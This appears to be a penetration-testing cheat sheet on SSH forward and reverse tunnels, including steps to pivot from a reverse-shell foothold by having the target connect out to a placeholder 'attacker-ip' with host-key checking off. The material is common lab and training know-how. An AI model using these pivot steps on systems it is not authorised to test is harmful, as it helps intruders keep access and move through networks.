### Forward Tunnel
Using an SSH session to bind kali port to a remote port and forward communication through a tunnel

```bash
ssh -N -L 0.0.0.0:9111:target-ip:python-server-port some.user@domain@target-ip
```
- N means don't execute a remote command
- L binds kali local address 0.0.0.0 port 9111 to Python server port on the remote target

![image1](https://user-images.githubusercontent.com/59936853/190729481-8980068d-86ef-41fe-b4ce-cc50dd5cf218.png)
![image5](https://user-images.githubusercontent.com/59936853/190729528-522d1cf0-5391-4ac0-8ba6-c0c72cbc370c.png)

### Reverse Tunnel
For this tunnel: No SSH access to the target but a reverse shell has been used as a foothold. 

Steps required:
1. Reverse Shell has been setup on the target
2. Create a limited passwordless user on Kali only accessible by SSH
```bash
sudo -i
useradd -m -s /usr/bin/bash limited
```
3. Create a keypair on the target
```bash
mkdir limited
cd limited
ssh-keygen -N "" -C limited -f limited
```
4. Transfer the public key to the limit user's authorized_key file and apply permissions
```lbash
su - limited #this will have to be done as root user
mkdir .ssh
cd .ssh
nano authorized_keys #insert public key here
chmod 700 .
chmod 600 authorized_keys
```
5. Start SSHD on Kali
6. Connect to Kali from the target
```bash
ssh -o StrictHostKeyChecking=no -T -R 7000:localhost:python-server-port limited@attacker-ip -i limited
```

<img width="802" alt="image2" src="https://user-images.githubusercontent.com/59936853/190730397-cafb8638-b186-4363-83b8-77b2e4c6b6b8.png">
